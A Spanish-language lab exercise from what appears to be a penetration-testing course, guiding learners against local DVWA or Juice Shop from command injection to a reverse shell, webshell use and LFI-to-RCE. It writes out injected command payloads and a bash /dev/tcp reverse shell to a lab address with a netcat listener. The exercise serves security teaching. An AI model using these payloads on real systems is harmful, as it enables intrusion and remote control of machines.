# 🏋️ Ejercicio 03: De vulnerabilidad web a shell

**Tiempo:** 60 min · **Blanco:** DVWA / Juice Shop local

---

## 🎯 Objetivo

Convertir vulnerabilidades web en una reverse shell.

## Paso 1: Inyección de comandos

En DVWA (Low) → **Command Injection**, en el campo de IP:

```
8.8.8.8; id
8.8.8.8; which nc python3 bash
```

**Responde:**
- ¿Qué comandos puedes ejecutar? ¿Qué intérpretes hay disponibles?

## Paso 2: Reverse shell por inyección

Prepara el listener (`nc -lvnp 4444`) y luego:

```
8.8.8.8; bash -i >& /dev/tcp/192.168.56.1/4444 0>&1
```

**Responde:**
- ¿Llegó la shell? Estabilízala a TTY.

## Paso 3: Webshell a shell (sube el nivel)

Sube una webshell (semana 09) y úsala para lanzar la reverse shell en vez de ejecutar comandos uno a uno.

**Responde:**
- ¿Por qué una reverse shell es mejor que ir comando a comando por la webshell?

## Paso 4: LFI a RCE (concepto/práctica)

Si tu objetivo tiene LFI, intenta `php://filter` para leer código y, si procede, un log envenenado para RCE.

**Responde:**
- ¿Lograste ejecución? ¿Qué condiciones hicieron falta?

## Paso 5: La cadena

**Responde:**
- Dibuja tu cadena: vulnerabilidad web → ejecución de comando → reverse shell → TTY.

---

## ✅ Al terminar

- [ ] Ejecuté comandos por inyección
- [ ] Obtuve una reverse shell desde la web
- [ ] Entiendo la cadena de web a shell estable

[← Adaptar exploit](02-adaptar-exploit.md) · [Siguiente: Encadenar →](04-encadenar.md)